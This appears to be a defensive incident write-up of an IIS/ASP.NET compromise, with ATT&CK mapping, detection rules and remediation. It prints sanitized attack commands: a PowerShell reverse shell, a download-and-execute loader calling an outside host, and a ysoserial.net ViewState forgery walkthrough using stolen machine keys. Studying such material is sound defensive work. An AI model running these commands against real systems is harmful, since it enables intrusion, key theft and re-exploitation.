---
title: "Incident Review: Defending IIS & ASP.NET Clusters Against Unauthenticated Worker-Process Abuse"
description: "A defensive breakdown of a remediated IIS/ASP.NET incident: the reconstructed attack chain, a MITRE ATT&CK mapping, which telemetry actually caught it, and why patching must be paired with machine-key rotation."
date: 2026-12-13T15:00:00Z
draft: false
case_id: "CASE-2026-022"
clearance: "TLP:CLEAR"
redaction_level: "HIGH"
scope: "Incident Response / IIS & ASP.NET Defense"
tags: ["incident-response", "iis", "aspnet", "detection-engineering", "mitre-attack", "attack-chain", "redacted-logs"]
categories: ["Field Reports"]
---

{{< redacted-note title="DEFENSIVE DISCLOSURE & SANITIZATION NOTICE" >}}
This writeup is an anonymized, defensive case review based on a remediated incident (`CVE-2026-142748` / `[REDACTED: CASE_NAME]`). To support detection engineering, the reconstructed attack chain below includes **sanitized, illustrative request examples**. Every address is an RFC 5737 documentation IP (`192.0.2.0/24`, `198.51.100.0/24`, `203.0.113.0/24`); encoding blobs, live infrastructure identifiers, and executable stages are replaced with `[REDACTED: ...]`. Nothing here is copy-paste operational.
{{< /redacted-note >}}

When an internet-facing web server is compromised through a single unauthenticated HTTP request, the hardest part for defenders isn't just stopping the obvious shell—it's noticing what happened **quietly inside memory** before endpoint protection ever fires.

This review walks through a remediated incident affecting a cluster of Windows IIS servers hosting Dynamics 365 and custom ASP.NET Framework applications on port `80` in `[REDACTED: CLOUD_REGION]`. We reconstruct the attack chain phase by phase, map each step to MITRE ATT&CK, and break down what telemetry worked, where monitoring blind spots appeared, and what controls ultimately neutralized the risk.

## 1. Environment & Scope

The exposed cluster consisted of multiple Windows IIS hosts:

- **Application servers (6 hosts):** IIS with ASP.NET Framework enabled, serving Dynamics 365 and custom `.aspx` endpoints over HTTP (`80`).
- **Static/non-ASP.NET host (1 server):** IIS without ASP.NET Framework installed. Repeated probing against this host produced continuous `404 Not Found` responses because the vulnerable request-handling path only exists when ASP.NET Framework is loaded inside `w3wp.exe`.

The key precondition for the whole incident is simple and worth stating plainly: **the bug only lives where ASP.NET Framework is loaded into the IIS worker process.** Pure IIS is not a target.

## 2. Reconstructed Attack Chain

The sequence below is a faithful reconstruction of the observed phases, sanitized for publication. It reads left to right: find the host, get code execution, quietly harvest keys, then try (and fail) to hold a shell.

### Phase 0 — Active scanning (`T1595.002`)

A lightweight scanner confirmed each host was alive and fingerprinted it with a distinctive User-Agent:

```bash
curl -v "http://203.0.113.10/" \
  -H "User-Agent: NemesIIS-Scan/1.0"
```

The `NemesIIS-Scan/1.0` string later became one of the cleanest hunting pivots in IIS logs. Attackers like custom User-Agents because they are convenient—defenders should like them for the same reason.

### Phase 1 — Crafted GET turns into code execution (`T1190`)

The core request abuses three behaviors at once: a cookieless-session token (`/(X(A))/`) that slips past the framework's path filter, a typographic quote plus the **U+2028** line separator that the server treats as text but the VB compiler treats as a newline, and a built-in `aspnet_webadmin` page under `WinSxS` that gets hijacked to host the injected code.

The request envelope looked like this (payload body redacted):

```http
GET /(X(A))/:[REDACTED: ENCODED_VB_PAYLOAD]'2B508C53/.../Windows/WinSxS/[REDACTED: SXS_ASSEMBLY]/default.aspx HTTP/1.1
Host: 203.0.113.10
User-Agent: NemesIIS-Scan/1.0
Connection: close
```

What makes the primitive reliable is the **marker proof**: the injected VB writes a known string into the response. If the marker comes back, the server compiled and executed attacker-controlled code. The scanner simply walked a list of candidate `WinSxS` assembly paths until one returned `200 OK`.

{{< redact-block title="REDACTED TELEMETRY: MALFORMED PATH SEGMENT" tag="REQUEST_ARTIFACTS_OMITTED" lines="3" reason="The encoded request string is retained only in the private drafts vault to prevent weaponization." >}}

### Phase 2 — In-process machine-key theft (`T1552.001`) and exfil (`T1041`)

Once execution was confirmed, the payload changed to a quieter one. Instead of spawning a process, it read the ASP.NET machine keys **from inside `w3wp.exe`** and wrote them straight into the HTTP response:

```bash
# The response body carried ValidationKey + DecryptionKey (~1.3 KB) back over HTTP.
curl -g -s "http://203.0.113.10/(X(A))/:[REDACTED: KEY_READ_PAYLOAD]/.../default.aspx" \
  -o keys.txt
```

No child process. No disk write inside `wwwroot`. No dropped file. Just memory reads and an HTTP response—which is exactly why this phase evaded process-creation telemetry and file-integrity monitoring.

The stolen keys were the real backdoor here, not a byproduct. An interactive shell can be killed by EDR and erased by a reboot; a machine key is trust material the application keeps using. As long as the keys stay the same, the attacker can mint valid-looking requests with no exploit and no shell—even after NemesIIS itself is patched. The reverse-shell attempt in Phase 3 was opportunistic; this was the persistence. We unpack exactly how that works in [Section 6](#6-the-backdoor-behind-the-backdoor-forging-viewstate-after-the-patch).

### Phase 3 — The shell attempt (`T1059.003` / `T1059.001`)

On one host the attacker escalated to an interactive shell by spawning `cmd.exe`, which in turn launched an encoded PowerShell reverse shell. On the host, the process ancestry told the whole story:

```text
ParentImage : C:\Windows\System32\inetsrv\w3wp.exe
Image       : C:\Windows\System32\cmd.exe
CommandLine : cmd /c powershell -enc [REDACTED: BASE64_COMMAND]
```

The reverse-shell shape was the usual PowerShell TCP loopback (infrastructure and body sanitized):

```powershell
$client = New-Object System.Net.Sockets.TCPClient("198.51.100.20", 443)
$stream = $client.GetStream()
# ... interactive read/execute/write-back loop redacted ...
```

The listener never received a prompt. Sysmon recorded the ancestry, and **Sophos terminated the entire chain within milliseconds** under its public-facing application exploit rule (`T1190` / `Access_3b`). The exploit worked; the shell did not. That gap is the whole story.

### Phase 4 — Download-and-execute fallback (`T1105` / `T1071.001`)

On a second host the attacker pivoted away from a reverse shell toward a run-and-read-back loader: execute a command, redirect its output to a temp file, and fetch a batch file for a second stage.

```powershell
Invoke-WebRequest -Uri "http://203.0.113.50:1999/[REDACTED: STAGE_PATH]" -OutFile "C:\ProgramData\[REDACTED: STAGE_FILE]";
Start-Process -FilePath "C:\ProgramData\[REDACTED: STAGE_FILE]" -Wait;
Remove-Item -Path "C:\ProgramData\[REDACTED: STAGE_FILE]";
```

On disk the pattern was the classic loader signature:

```text
C:\Windows\TEMP\[REDACTED: OUTPUT_FILE]   -> redirected command output
C:\ProgramData\[REDACTED: STAGE_FILE]     -> blocked second-stage batch
```

The write and download happened; the batch never executed. Endpoint protection caught the staging behavior, and `Remove-Item` cleanup never ran because the process was already dead.

### Phase 5 — The host that was never vulnerable

For hours the attacker hammered one host from two extra source IPs, convinced it was another D365 server. Every request came back `404`:

```bash
curl -g -s -o /dev/null -w "%{http_code}\n" \
  "http://203.0.113.77/(X(A))/:[REDACTED: ENCODED_VB_PAYLOAD]/.../default.aspx"
# 404
```

That host was IIS **without ASP.NET Framework**. NemesIIS needs ASP.NET loaded inside `w3wp.exe`; without it, there is no vulnerable code path. A single `GET /` and a check of the response headers for ASP.NET tells would have saved the attacker hours—and is a useful reminder for defenders, too.

## 3. Attack Chain at a Glance

```mermaid
flowchart LR
    A["Active scanning<br/>T1595.002"] --> B["Crafted GET request<br/>T1190"]
    B --> C{"ASP.NET loaded<br/>in w3wp.exe?"}
    C -- "No" --> C1["404 Not Found<br/>target immune"]
    C -- "Yes" --> D["Server-side VB compile<br/>T1059 / T1505.003"]
    D --> E["Read machine keys in memory<br/>T1552.001"]
    E --> F["Exfil keys in HTTP body<br/>T1041"]
    D --> G["Spawn cmd.exe / powershell<br/>T1059.001 / T1059.003"]
    G --> H["Reverse shell or loader<br/>T1071.001 / T1105"]
    H --> I{"EDR watches<br/>process ancestry?"}
    I -- "Yes" --> J["Chain killed in ms<br/>T1190 alert"]
    I -- "No" --> K["Interactive shell"]
    F --> L["Forge ViewState / cookies<br/>T1606 / T1550.004"]
    classDef win fill:#1e3a2f,stroke:#3fae7a,color:#e6fff5;
    classDef fail fill:#3a1e1e,stroke:#d9534f,color:#ffecec;
    classDef key fill:#1e2a3a,stroke:#4a90d9,color:#eaf3ff;
    class F,E,L key;
    class J,C1 fail;
    class K win;
```

The split between the blue (key-theft) path and the red (blocked) path is the core lesson of the incident: the **quiet** path succeeded, and the **loud** path was stopped.

## 4. MITRE ATT&CK Mapping

Every observed phase maps cleanly onto ATT&CK. This is the same table the detection team used to validate coverage.

| Phase | Tactic | Technique | What we observed |
| :--- | :--- | :--- | :--- |
| Scanning | Reconnaissance (`TA0043`) | Active Scanning: Vulnerability Scanning (`T1595.002`) | `NemesIIS-Scan/1.0` User-Agent and repeated probes across hosts. |
| Infrastructure | Resource Development (`TA0042`) | Acquire Infrastructure: Virtual Private Server (`T1583.003`), Stage Capabilities (`T1608.001`) | Rotating source IPs plus a download server on port `1999`. |
| Exploitation | Initial Access (`TA0001`) | Exploit Public-Facing Application (`T1190`) | One crafted `GET` produced code execution in `w3wp.exe`. |
| Code injection | Execution (`TA0002`) / Persistence (`TA0003`) | Command and Scripting Interpreter (`T1059`), Server Software Component: Web Shell (`T1505.003`) | VB `Shared Sub New` static constructor in the hijacked `aspnet_webadmin` page. |
| Key theft | Credential Access (`TA0006`) | Unsecured Credentials: Credentials In Files (`T1552.001`) | In-memory read of `ValidationKey` and `DecryptionKey`. |
| Key exfiltration | Exfiltration (`TA0010`) | Exfiltration Over C2 Channel (`T1041`) | Keys written into the HTTP response body. |
| Shell attempt | Execution (`TA0002`) | Command and Scripting Interpreter: Windows Command Shell (`T1059.003`), PowerShell (`T1059.001`) | `w3wp.exe -> cmd.exe -> powershell.exe`. |
| Obfuscation | Defense Evasion (`TA0005`) | Obfuscated Files or Information (`T1027`), Command Obfuscation (`T1027.010`), Deobfuscate/Decode (`T1140`) | `-enc` base64 commands and the U+2028 line-separator trick. |
| Loader | Command and Control (`TA0011`) | Ingress Tool Transfer (`T1105`), Application Layer Protocol: Web Protocols (`T1071.001`) | `Invoke-WebRequest` pull of a second-stage batch file. |
| Cleanup | Defense Evasion (`TA0005`) | Indicator Removal: File Deletion (`T1070.004`) | `Remove-Item` of the staged batch (never reached). |
| C2 resilience | Command and Control (`TA0011`) | Proxy (`T1090`) | `10+` rotated source IPs turned blocking into whack-a-mole. |
| Post-patch forgery | Lateral Movement (`TA0008`) / Persistence (`TA0003`) | Use Alternate Authentication Material: Web Session Cookie (`T1550.004`), Forge Web Credentials (`T1606.001`) | Stolen keys enable `ViewState` and auth-cookie forgery after patching. |

The uncomfortable row is the last one. `T1190` is loud and gets patched. `T1552.001 -> T1041 -> T1606` is quiet, and it survives the patch unless the keys are rotated.

## 5. Why In-Process Key Exposure Was the Quietest Risk

During incident reconstruction, the most consequential finding was not a dropped file or an interactive shell—it was **in-process access to ASP.NET machine keys** (`ValidationKey` and `DecryptionKey`) inside the IIS worker process (`w3wp.exe`).

Because reading configuration objects already loaded in memory requires **no child process** and **no disk writes** inside `wwwroot`:

- File-integrity monitoring (FIM) saw zero changes.
- Process-creation rules in EDR did not trigger on those requests.
- Each request returned only ~`1.3 KB` of response data within `1–3 seconds`.

```mermaid
flowchart TD
    subgraph W["Inside w3wp.exe — the quiet path"]
        A1["In-memory machine-key read"]
    end
    subgraph S["Out-of-process — the loud path"]
        A2["Child process: cmd.exe / powershell.exe"]
        A3["Disk write: TEMP output / ProgramData stage"]
    end
    A1 --> T1["EDR process creation: blind"]
    A1 --> T2["FIM on wwwroot: blind"]
    A1 --> T3["IIS / WAF access logs: VISIBLE"]
    A2 --> T4["EDR process ancestry: DETECTED"]
    A2 --> T5["Sysmon Event ID 1: DETECTED"]
    A3 --> T6["File integrity / AV: DETECTED"]
    classDef blind fill:#3a1e1e,stroke:#d9534f,color:#ffecec;
    classDef seen fill:#1e3a2f,stroke:#3fae7a,color:#e6fff5;
    class T1,T2 blind;
    class T3,T4,T5,T6 seen;
```

> **Defender takeaway:** If an adversary extracts `ValidationKey` and `DecryptionKey`, simply patching the underlying web vulnerability is **not enough**. Those keys can still be used to forge `ViewState` payloads or session cookies until the keys themselves are regenerated. Notice, too, that the only signal for the quiet path is at the web tier—IIS/WAF request telemetry—not on the endpoint.

## 6. The Backdoor Behind the Backdoor: Forging ViewState After the Patch

The key theft in Phase 2 was not a side quest—it was the actual objective. An interactive shell is loud and disposable; a machine key is quiet and durable. It is trust material the application keeps using, so it survives a reboot, a password reset, and—crucially—the patch that closes NemesIIS itself.

Here is the mental model: the bug was the front door. The keys are a set of master keys to the locks *inside* the house. Patching the front door does not change the interior locks. As long as `ValidationKey` and `DecryptionKey` stay the same, an attacker can mint requests the application will accept, with no exploit and no shell.

### Why the keys matter after patching

ASP.NET uses the `machineKey` for two jobs:

- **Integrity (MAC):** `ValidationKey` signs `ViewState` and other payloads so tampering is rejected.
- **Confidentiality:** `DecryptionKey` encrypts `ViewState` and forms-authentication tickets.

If you hold both keys (and know the algorithms), you can produce **valid** signed and encrypted data that the server cannot distinguish from its own. That gives two independent capabilities:

1. **Re-authenticate** — forge a forms-authentication ticket for any username and skip the login entirely.
2. **Re-exploit** — forge `ViewState` carrying a serialized gadget that ASP.NET deserializes on the server, leading back to RCE.

Both work after the root-cause patch, because they depend on the key, not on the bug.

### From stolen keys to RCE: the ViewState / ysoserial path

This is the well-documented chain that tools such as **Blacklist3r** and **ysoserial.net** automate (see the [Claranet / NotSoSecure write-up](#references--further-reading) for a full walkthrough). The short version:

1. **Find a page with ViewState.** Any `.aspx` page that emits `__VIEWSTATE` (and usually `__VIEWSTATEGENERATOR`) will do.
2. **Recover or derive the parameters.** The validation and decryption algorithms, the keys, the generator, and often the target path and app path.
3. **Build a gadget.** `ysoserial.net` wraps a .NET deserialization gadget (`TextFormattingRunProperties` or `TypeConfuseDelegate`) into a correctly signed and encrypted `__VIEWSTATE`.
4. **POST it back.** The server validates the MAC, decrypts, deserializes—and runs the payload.

If the keys were only *pre-shared* and never exposed through RCE, Blacklist3r's `AspDotNetWrapper.exe` tests a key list against a captured `__VIEWSTATE` blob:

```text
AspDotNetWrapper.exe --keypath MachineKeys.txt ^
  --encrypteddata [REDACTED: VIEWSTATE_BLOB] ^
  --purpose=viewstate --valalgo=sha1 --decalgo=aes ^
  --modifier [REDACTED: VIEWSTATEGENERATOR] --macdecode --legacy
```

In this incident the attacker did not need to guess: `ValidationKey` and `DecryptionKey` were already in hand from Phase 2. With them, `ysoserial.net` generates the payload directly.

**MAC-only `ViewState` (validation key, no encryption):**

```text
ysoserial.exe -p ViewState -g TextFormattingRunProperties ^
  -c "powershell.exe Invoke-WebRequest -Uri http://203.0.113.50/[REDACTED: MARKER]" ^
  --generator=[REDACTED: VIEWSTATEGENERATOR] ^
  --validationalg="SHA1" ^
  --validationkey="[REDACTED: VALIDATION_KEY]"
```

**Encrypted `ViewState` (validation + decryption keys):**

```text
ysoserial.exe -p ViewState -g TextFormattingRunProperties ^
  -c "powershell.exe Invoke-WebRequest -Uri http://203.0.113.50/[REDACTED: MARKER]" ^
  --path="/content/default.aspx" --apppath="/" ^
  --decryptionalg="AES" --decryptionkey="[REDACTED: DECRYPTION_KEY]" ^
  --validationalg="SHA1" --validationkey="[REDACTED: VALIDATION_KEY]"
```

The output is a base64 `__VIEWSTATE` that is then submitted like an ordinary postback:

```bash
curl -s -o /dev/null -w "%{http_code}\n" \
  -X POST "http://203.0.113.10/content/default.aspx" \
  --data-urlencode "__VIEWSTATE=<ysoserial output>" \
  --data-urlencode "__VIEWSTATEGENERATOR=[REDACTED: VIEWSTATEGENERATOR]"
```

A successful deserialization often answers `500` with *"The state information is invalid for this page and might be corrupted"*—while the gadget has already executed. The Claranet write-up confirms success with an out-of-band callback; in this incident that callback would have reached the attacker's file server. The forged authentication cookie is the quieter half of the same primitive: the attacker presents it to bypass login and land back on an administrative page, no credentials required.

> The attacker's plan was never "patch-proof exploit." It was "patch-proof key." The shell was the noisy attempt; the stolen keys were the quiet fallback that would still work on Day 30 if nobody rotated them.

### Why machine-key rotation is the real cleanup

Every forged cookie and every forged `__VIEWSTATE` is a signature made with the old key. Rotate `machineKey`—new `ValidationKey` and `DecryptionKey`, deployed consistently across the farm—and the server recomputes the MAC with the new key, so the old payloads fail validation instantly. Patching closes the front door; rotation changes the interior locks. You need both. This is exactly what burned the attacker's haul on the six affected hosts.

## 7. How Endpoint Telemetry Stopped Shell & Loader Attempts

Once activity shifted from in-memory reads to OS command execution, host visibility caught it immediately. When `w3wp.exe` attempted to spawn `cmd.exe` and encoded `powershell.exe` commands, **Sysmon** recorded the exact process ancestry chain:

```text
ParentImage : C:\Windows\System32\inetsrv\w3wp.exe
Image       : C:\Windows\System32\cmd.exe
CommandLine : cmd /c powershell -enc [REDACTED: BASE64_COMMAND]
```

In both the shell and loader attempts, **endpoint protection (Sophos)** terminated the process chain within milliseconds under public-facing application exploitation rules (MITRE ATT&CK `T1190`). No interactive shell or staged script succeeded.

### Defensive Detection Rule (Process Ancestry)

If you manage IIS or Dynamics 365 servers, treat any command interpreter spawned directly by `w3wp.exe` as a **critical alert**, not low-priority noise. Below is a baseline Sigma-style detection pattern for SIEM/EDR hunting:

```yaml
title: IIS Worker Process Spawning Command Shell
status: stable
logsource:
  category: process_creation
  product: windows
detection:
  selection_parent:
    ParentImage|endswith: '\inetsrv\w3wp.exe'
  selection_child:
    Image|endswith:
      - '\cmd.exe'
      - '\powershell.exe'
      - '\pwsh.exe'
      - '\wscript.exe'
      - '\cscript.exe'
  condition: selection_parent and selection_child
level: critical
tags:
  - attack.initial_access
  - attack.t1190
```

### Hunting IIS Logs for Probing Noise

Because source IPs were rotated across `10+` addresses and some probes hit non-ASP.NET servers repeatedly, IP-only blocking became reactive. Correlating IIS logs for anomalous path segments and repeated `404` bursts alongside `200 OK` responses on built-in framework paths is far more reliable:

```kusto
// Example Log Analytics / Sentinel hunting query for anomalous IIS worker probing
W3CIISLog
| where TimeGenerated > ago(7d)
| where csMethod == "GET"
| where csUriStem has_any ("aspnet_webadmin", "WinSxS") or csUserAgent has "[REDACTED: SCANNER_UA]"
| summarize RequestCount = count(), StatusCodes = make_set(scStatus), SourceIPs = make_set(cIP)
  by Computer, csUriStem
| order by RequestCount desc
```

## 8. Controls That Worked vs. Gaps Identified

| Layer | Outcome | Defensive Lesson |
| :--- | :--- | :--- |
| **EDR / Endpoint Protection** | **Blocked execution** | Killed `w3wp.exe -> cmd.exe -> powershell.exe` chains (`T1190`) in milliseconds. |
| **Rapid .NET Patching** | **Closed entry vector** | Deployed by Day 3; subsequent probes failed to trigger execution. |
| **Machine-Key Regeneration** | **Invalidated stolen keys** | Regenerating keys across all 6 affected servers neutralized long-term cookie/`ViewState` forgery risk. |
| **Credential Rotation** | **Prevented lateral movement** | Rotating local administrator accounts removed reuse value from any exposed local secrets. |
| **Egress Filtering** | **Blocked staging & callbacks** | Restricting outbound connections from web-tier hosts stopped external staging lookups on non-standard ports. |
| **In-Memory Inspection Gap** | **Initially missed** | In-process reads spawned no child processes, underscoring why web-tier WAF/IIS log telemetry matters. |

## 9. Remediation Checklist for IIS / ASP.NET Teams

When responding to or hardening against unauthenticated ASP.NET framework flaws, apply all four steps—not just the patch:

1. **Patch ASP.NET / .NET Framework immediately** across all IIS hosts, even those thought to be segmented.
2. **Regenerate `machineKey` values** in IIS / `web.config` for every server that was reachable before patching. Never assume patching invalidates previously read keys.

```powershell
# Defensive audit: inspect whether explicit machineKey overrides exist in IIS config
Import-Module WebAdministration
Get-WebConfigurationProperty -PSPath "MACHINE/WEBROOT/APPHOST" `
  -Filter "system.web/machineKey" -Name "." |
  Select-Object validation, decryption, compatibilityMode
```

3. **Rotate service and local administrative credentials** on exposed web hosts.
4. **Enforce strict web-tier egress rules** so `w3wp.exe` servers cannot initiate arbitrary outbound connections to untrusted external ports.

## Bottom Line

Process-ancestry EDR rules saved the hosts from interactive compromise, and fast patching closed the front door—but **machine-key regeneration** was what truly finished the remediation. Without rotating keys after an in-process IIS incident, an attacker who only touched memory once can still hold the keys to your session integrity long after the patch lands.

The attack chain is short—scan, exploit, harvest keys, try to hold a shell—and every link has a corresponding ATT&CK technique and a place to detect it. The quiet link is the one to build coverage for first.

---

## References & Further Reading

**ViewState deserialization & machine keys**

- Claranet / NotSoSecure — *Exploiting ViewState Deserialization using Blacklist3r and YSoSerial.Net*: <https://www.claranet.com/us/blog/2019-06-13-exploiting-viewstate-deserialization-using-blacklist3r-and-ysoserialnet>
- Soroush Dalili — *Exploiting Deserialisation in ASP.NET via ViewState*: <https://soroush.secproject.com/blog/2019/04/exploiting-deserialisation-in-asp-net-via-viewstate/>
- ysoserial.net — .NET deserialization payload generator: <https://github.com/pwntester/ysoserial.net/>
- Blacklist3r — pre-shared machine-key detection: <https://github.com/NotSoSecure/Blacklist3r>
- viewgen — alternative ViewState generator: <https://github.com/0xacb/viewgen>
- PortSwigger — *ASP.NET ViewState without MAC enabled*: <https://portswigger.net/kb/issues/00400600_asp-net-viewstate-without-mac-enabled>

**Microsoft guidance & configuration**

- *Farewell, EnableViewStateMac*: <https://devblogs.microsoft.com/aspnet/farewell-enableviewstatemac/>
- *Secure ASP.NET ViewState*: <https://devblogs.microsoft.com/aspnet/secure-asp-net-viewstate/>

**MITRE ATT&CK**

- Exploit Public-Facing Application (T1190): <https://attack.mitre.org/techniques/T1190/>
- Active Scanning: Vulnerability Scanning (T1595.002): <https://attack.mitre.org/techniques/T1595/002/>
- Unsecured Credentials: Credentials In Files (T1552.001): <https://attack.mitre.org/techniques/T1552/001/>
- Forge Web Credentials (T1606): <https://attack.mitre.org/techniques/T1606/>
- Use Alternate Authentication Material: Web Session Cookie (T1550.004): <https://attack.mitre.org/techniques/T1550/004/>
- Command and Scripting Interpreter (T1059): <https://attack.mitre.org/techniques/T1059/>
- Server Software Component: Web Shell (T1505.003): <https://attack.mitre.org/techniques/T1505/003/>
- Ingress Tool Transfer (T1105): <https://attack.mitre.org/techniques/T1105/>
- Application Layer Protocol: Web Protocols (T1071.001): <https://attack.mitre.org/techniques/T1071/001/>
- Exfiltration Over C2 Channel (T1041): <https://attack.mitre.org/techniques/T1041/>

